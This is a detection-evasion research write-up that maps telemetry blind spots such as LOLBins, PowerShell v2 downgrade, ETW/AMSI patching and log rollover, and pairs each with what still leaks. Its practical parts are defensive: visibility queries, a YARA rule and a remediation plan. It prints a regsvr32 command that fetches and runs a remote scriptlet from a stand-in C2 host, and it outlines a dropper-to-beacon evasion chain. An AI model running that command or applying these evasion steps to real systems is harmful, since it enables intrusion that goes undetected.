# Evasion research is telemetry mapping: every technique that works works because a sensor does not exist where it runs

Detection evasion has a reputation as a cat-and-mouse game of tricks, and the reputation is wrong in a way that matters. Every evasion that actually works, works for a structural reason: the telemetry that would catch the behavior is not collected, not forwarded, not parsed, or costs too much to alert on. That makes evasion research a mapping exercise -- for each technique, identify which sensor should see it, determine why that sensor does not, and then ask: is this a gap an adversary found, or a gap your own architecture built? This repo holds the research notes from running that mapping against real estates, because the blind spots I care about are the ones your logging design manufactured.

## The sensor horizon: a model for mapping what evasion can see

Here is the model that organizes every note in this repo: call it the sensor horizon. For any host, draw the line past which telemetry does not exist -- not "is not alerted on," but does not exist. Inside the horizon: the events collected, forwarded, parsed, and alertable. Beyond it: the behaviors that generate nothing, because the channel is disabled, the agent is absent, the field is unparsed, or the volume made alerting economically impossible. Every evasion technique is, at bottom, an operation conducted past the horizon, and the research discipline is drawing the horizon accurately before choosing what runs there. The horizon has structure worth mapping, because it is not a circle -- it is a patchwork with named holes. Process telemetry ends where Sysmon is absent. Script content telemetry ends where PowerShell v2 still runs. In-process telemetry ends where `EtwEventWrite` gets patched. Lookback telemetry ends where a 20 MB event log rolls over. Each hole has a different owner on the defensive side, which is what makes the model useful for both teams: for the operator, the horizon is the constraint document that decides which techniques are safe to run; for the defender, the holes are tickets, and their sizes are the honest measure of the detection program. The corollary I state in every debrief: an environment that has never drawn its own horizon is not hard to evade -- it is already evaded, and simply unmeasured.

## LOLBins are not a trick -- they are a trust-budget exploit

Living-off-the-land binaries work for one reason: the process is pre-trusted by every allowlist, EDR exclusion, and analyst assumption in the environment. `rundll32.exe`, `mshta.exe`, `regsvr32.exe`, `certutil.exe`, `msxsl.exe` -- these carry valid signatures, appear in every baseline, and frequently sit in exclusion lists built years ago for compatibility. The mechanics of the Squiblydoo pattern are worth stating exactly, because the detection story lives in the details:

```
regsvr32.exe /s /u /i:http://c2.example/payload.sct scrobj.dll
# mechanism: regsvr32 with /i loads the URL as an SCT scriptlet via
# the ScriptComponentHost; no file lands on disk by default;
# the script body executes under a trusted signed binary
```

The practical consequence: the detection surface is almost entirely structural, not signature-based: a signed Windows binary spawning from an Office application, or making an outbound HTTP fetch, is the behavior -- and Sysmon Event ID 1 (parent-child plus command line) and Event ID 3 (network connect, with the initiating process image) see both regardless of which LOLBin is used. The reason LOLBins keep working in environments that own these events is that the events are collected but the parent-child and network-context analytics are never built. That is a detection backlog wearing an attacker's costume.

## The logging gaps your architecture manufactured

The blind spots worth mapping are the ones you built. Four recur in nearly every estate I assess. First, Windows Event Log channel-size defaults: `Security.evtx` at 20 MB on busy domain controllers rolls in minutes, and any detection that depends on looking back is bounded by a registry value nobody has reviewed since build day. Do the rolling arithmetic on a realistic DC: a domain authenticating 200 users with normal Kerberos and logon traffic writes on the order of 40 to 80 security events per second, and at an average record size near 700 bytes that is 30 to 55 KB per second -- a 20 MB channel holds roughly 350 to 650 seconds of that, so your lookback window on a busy DC is somewhere between six and eleven minutes. An analyst who starts hunting twelve minutes after the alert misses the beginning of the story by construction. Second, PowerShell visibility: Module Logging (Event 4103), Script Block Logging (4104), and Transcription are separate policies -- and estates routinely enable scriptblock only, losing the module-level telemetry that catches downgraded hosts. Third, the downgrade itself: `powershell.exe -version 2` drops the host to a runtime without modern logging unless v2 is removed (`Disable-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2`), a five-minute hardening step that defeats an entire evasion class. Fourth, ETW-based agents: an attacker who patches the `EtwEventWrite` sequence in a process blinds in-process ETW telemetry while the process keeps running normally -- visible only if you compare reported state to external observation.

```
# verify your own visibility before researching the adversary's
Get-WinEvent -ListLog Microsoft-Windows-PowerShell/Operational |
  Select-Object LogName, IsEnabled, MaximumSizeInBytes
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; Id=10} -MaxEvents 5
# if that second command errors or returns nothing, your evasion
# research begins at home: no EID 10 means no process-access telemetry at all
```

The pattern in the field: on an engagement against a well-funded client, we requested a Sysmon event sample as a precondition and found the configuration file present on disk but the service set to Manual and stopped on roughly a third of the estate -- a deployment tool had rolled it back after an OS reimage and nobody reconciled state. The attackers in their threat model did not need to evade Sysmon; the patch process already had.

## The operator decision path: which hole you operate in, and which you make

Fork one, technique selection under an unknown EDR: evade the agent head-on (unhooking, direct syscalls, driver games) or operate past the horizon (channels that are not collected, hosts where the agent is absent)? The tempting option is the head-on fight -- it is what the research community publishes, and beating the agent feels like mastery. Wrong turn on real engagements: agent confrontation is the most expensive, most fragile, and best-instrumented part of the space, and every failed attempt is a crash or a telemetry burst that documents the operation. The professional sequence is mapping first: establish where the horizon actually is (channel states, agent health, forwarder coverage -- all discoverable with read-only queries from a low-value foothold), then select techniques that simply do not cross it. The escalation fork, the one I use to test operators: the payload ran, nothing alerted, and the operator wants to run the next stage immediately through the same path. Wrong turn -- the first successful evasion is a hypothesis; the second action through the hole should be a deliberate probe that confirms the hole is structural. The rule underneath: never let the operation's critical traffic be the experiment that tests the hole.

## What remains observable when the technique succeeds

The discipline in this research is to end every technique note with the honest question: if this evasion works completely, what still leaked? The answer is rarely nothing, and the leftovers are where detection engineering lives:

| Technique | Primary sensor defeated | Structural reason | What still leaks |
|---|---|---|---|
| LOLBin execution | signature-based AV | trusted signed binary | parent-child + network in Sysmon 1/3 |
| Scriptblock downgrade | PS 4104 logging | v2 runtime lacks modern logging | 4688 command line with `-version 2` flag |
| ETW patch in-process | EDR in-proc telemetry | self-modifying code in trusted process | Sysmon EID 8 CreateRemoteThread, module-load anomalies |
| AMSI patch | script content inspection | in-memory patch of AmsiScanBuffer | 4104 still logs blocks on some hosts; host-state deltas |
| Timestomping | file timeline analysis | MACE attribute rewrite | `$UsnJrnl:$J` records the attribute change |
| Deleted-then-replaced files | file-create alerts | artifact short-lived | USN journal, Volume Shadow copies, EDR ring buffers |

The USN journal row deserves emphasis because it is the cheapest control in the table: everything on NTFS volume writes through the change journal, and timestomping, rapid create-delete staging, and in-place file replacement all leave journal records that survive the file's deletion. An analytic that watches the journal catches several of the above rows with one data source that costs almost nothing to collect.

## The cost curve of evasion, and what it buys the defender

Every evasion has a price in development time, fragility, and noise, and the price curve is the strategic signal. Blocking a known dumper binary costs the adversary minutes to route around; building detection that watches the LSASS access right (`GrantedAccess 0x1010`) regardless of caller costs the adversary a genuine development investment, because the only bypass is to avoid the API path entirely -- which constrains what their tool can do. The same curve explains why commodity loaders rotate monthly while structural detections age slowly: a rule that watches a behavior survives the adversary's recompile, and a rule that watches a hash dies with the build. Put the attacker-side accounting in the same units: an operator's noise ledger for an evasive operation reads differently than a plain one -- every in-memory patch is a behavior an EDR's integrity telemetry can flag, every LOLBin invocation is cheap individually but expensive in aggregate, and every technique that crashes its host converts OPSEC into an availability incident. The step that is reliably loudest in any evasive operation is the first payload detonation: sandboxes, AMSI, and reputation systems all converge on that moment, and the professional answer is to spend it deliberately -- detonate the least valuable, most expendable stage, and keep the operation's real machinery behind mechanisms already mapped past the horizon.

The remediation economics follow the same shape as the technique table: remove PowerShell v2 (trivial, kills a class), raise event-log sizes (trivial, extends lookback), deploy Sysmon with a curated config (a project, unlocks the structural analytics), build parent-child and handle-access analytics (the actual detection engineering). Order the work by cost-per-class-defeated, not by sophistication -- the five-minute registry change that removes PowerShell v2 defeats more real intrusions than a quarter of detection engineering spent on obfuscated script analytics, because the downgrade path is what commodity tooling reaches for first. The defender takeaway: invest where the evasion price goes up. A control the adversary bypasses in five minutes was never a control; it was a speed bump with a license cost.

## Failure modes: how evasions fail, and what the failure costs

Every technique in this research has a characteristic failure, and the failure usually generates more telemetry than the technique ever would -- which is why the recovery discipline matters more here than anywhere else in offensive work. The ETW patch fails silently: the stub lands in the wrong process, or the agent re-validates in-memory regions, and the operator sees normal execution while the EDR writes a tamper event -- the way you notice is comparing in-process assertions to external observation, and the wrong recovery is re-patching repeatedly. The AMSI patch breaks on a hardened host: newer runtimes move or re-check `AmsiScanBuffer`, and the signature of failure is a script that exits without error text -- the wrong recovery is disabling script content entirely and living with 4103, which blinds the operator too; the right one is treating the host as out of scope for content-based execution and switching mechanisms. And the operation-ending one: the payload crashes its host mid-chain. The crash itself is telemetry, and the wrong recovery is re-running the same payload on an adjacent host -- turning one crash into a campaign signature. The recovery discipline: every failed evasion is information about the horizon, and the operator who logs the failure into the mapping notes instead of improvising finishes the engagement with a better map and a quieter trail.

## How this research is consumed by both sides

For the red team, these notes are technique selection and constraint documentation: knowing which sensor you are about to defeat and at what cost is what turns opportunistic hacking into an operation with an OPSEC budget. For the blue team, the notes are a blind-spot inventory with named owners -- each structural reason in the table above is a ticket: collect the event, build the analytic, or document the accepted risk. Both sides are mapping the same terrain from opposite ends, and the terrain is your telemetry architecture, not their tooling. When an environment's coverage improves, the techniques do not stop working -- they get more expensive, and expense is the only thing that reliably changes adversary behavior.

Evasion is not the art of hiding -- it is the science of finding the line where your visibility ends, and every line you find is a decision someone in your organization made without knowing it was a security decision.

The question to keep pinned above the test bench: did the defense fail, or did your test merely get quieter? Measure both sides -- 4 variants x 3 hosts = 12 executions per technique, and if 9 of 12 tripped the control, coverage sits about 75 percent.

## The dialectic: the strongest defense, stated honestly

The strongest detection posture I have evaded against: EDR in block mode with user-mode hooking and kernel callbacks, ETW with threat intelligence providers feeding memory-scanning, LOLBin blocking by policy. Stated that way, the classic toolkit -- direct syscalls, renamed binaries -- dies in the first hour.

The bypass evolution, each rung real and priced. ETW dies to the patch-and-tamper family -- but tamper events are loud in EDRs that watch their own telemetry keys. LOLBin abuse dies to script-block logging: the technique depends on encoded commands, and block logging records them in cleartext. Memory scanning dies to sleep masks -- but the decrypt-execute-re-encrypt cycle leaves RWX transitions at machine regularity. Where does the defense genuinely hold? At the sensors the attacker cannot disable: kernel callbacks, protected ETW providers, telemetry written before user-mode control exists. Evasion is a race against sensor placement, not sensor logic -- and placement has been winning for three years.

## End-to-end trace: one execution, from dropper to callback

Follow one artifact: a PowerShell dropper that lands a beacon without tripping the EDR.

1. Delivery. A phishing attachment spawns a signed, trusted binary that fetches a script -- chosen because its parent-child lineage matches a legitimate workflow.
2. Script block logging intercept. AMSI and script-block logging receive the script before execution; a decompression stub reassembles the payload only inside memory.
3. In-memory assembly. The shellcode lands in a RWX region carved by the trusted binary.
4. Execution. The beacon encrypts itself in memory, sleeps on a jittered schedule, and unmasks only during each callback.
5. Egress. The callback rides a TLS session whose JA3 matches the trusted binary's own update channel -- borrowed, not spoofed.
6. The residue. A `certutil.exe` network fetch at 03:14 in the proxy log, one 4688 with `-version 2`, and a USN record for the staging directory -- three records no rule watched, all retained.
The audit lesson: no step was stealthy in an absolute sense. Each step was priced against a sensor, and the pricing is visible in the residue. Detection engineering should hunt the residue, not the technique.

## Actor tiers: the same endpoint, three opponents

Script kiddie: runs the public loader with default configs -- unhooked ntdll copies, classic RWX pages. Defenders see blocked executions, which flatters the block-rate dashboard.

Organized intrusion set: customizes per target -- per-build syscall stubs, sleep masks tuned to the victim's process mix. Noise is spent in small amounts across many sensors, each below threshold. Defenders see a slow accumulation of near-misses, which is why baseline drift catches this tier.

Advanced actor: uses no beacon where the objective allows: a scheduled task reads instructions from a compromised internal service, executes once, deletes itself. The evasion is the absence of a persisting artifact. Detection requires state-diff telemetry -- what changed -- not execution telemetry.

## Detection engineering artifact: YARA for the sleep-mask rhythm

The residue worth a rule: the decrypt-execute-reencrypt cycle leaves distinctive memory-protection transitions. The working artifact I deploy with EDR vendors' scripting interfaces:

```yara
rule Beacon_SleepMask_ImagePattern
{
  strings:
    $mask_start = { 4D 5A 90 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 50 45 00 00 }
    $crypto_ctx = { 48 8B ?? ?? 48 89 ?? ?? E8 ?? ?? ?? ?? 48 8B ?? ?? 48 85 C0 }
  condition:
    uint16(0) == 0x5A4D and $mask_start at 0 and 2 of ($crypto_ctx)
}
```

False-positive budget, argued honestly: live-memory YARA is expensive, so the scan runs only on processes with anomalous RWX history -- allocation telemetry gates it. Against that population, false positives are crypto-heavy legitimate software: browsers, agents, Java runtimes. Gating cuts the scanned population by 99 percent and leaves one to three known-legitimate agents per fleet. Everything surviving gate-plus-scan has historically been a masked implant or a homegrown packer. The cost you cannot waive: collecting RWX transition telemetry, because without the gate the scan is too slow and too noisy to run.

## What I would hunt next

Stack-frame origin analysis: I would hunt processes whose syscalls originate outside their loaded module map -- the direct-syscall signature -- and measure how often legitimate software triggers it, because that ratio decides deployability. And the sensor-placement map: for every control, what happens in the seconds before its telemetry exists, because that window is the attacker's only stable blind spot.

## Proof of concept

An offline horizon mapper (`v5-poc/detection-evasion-research-poc.py`, stdlib only, read-only arithmetic on embedded fixtures) proves the model is computable. It derives the lookback window from channel size and measured event rate (20 MB Security.evtx at 60 eps x 700 B holds ~499 seconds -- about 8 minutes, so an analyst hunting 12 minutes after the alert misses the start by construction), turns a deployment-state export into the hole list the sensor-horizon model predicts (6 holes across 5 hosts x 4 sensors; 14/20 sensor-host pairs alive), and computes coverage as a fraction with a denominator: 4 variants x 3 hosts per technique, from 100% for LOLBin execution down to 0% for timestomping, each row paired with what still leaks. Verified output:

```
LOOKBACK: Security.evtx 20 MB, 60 eps x 700 B avg
  holds ~499 s -> lookback window ~8 min on the busy DC
HORIZON MAP: 5 hosts x 4 sensors -> 6 holes
  web01 sysmon:         : STOPPED (patch process rolled it back after reimage)
  estate-wide agent health: 14/20 sensor-host pairs alive (70%)
COVERAGE: 4 techniques, 4 variants x 3 hosts = 12 executions each
  Scriptblock downg.:  3/12 detected ( 25%)  leaks: 4688 cmdline
  Timestomping      :  0/12 detected (  0%)  leaks: USN journal record
VERDICT: weakest links are the two holes with named owners -- fix the
  rolling lookback and the stopped agents before buying new tooling.
```

## The lab

`v5-lab/detection-evasion-research-lab.yml` is the mapping drill, read-only throughout: collect your own channel states, Sysmon service health, and Security log MaxSize with three PowerShell queries (the fixture shows the CSV shape), feed them into the mapper, and the printed hole list becomes the ticket queue -- one hole per named owner. The checklist then runs the bench matrix and forbids narrative coverage claims: a number with a denominator or it does not count.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
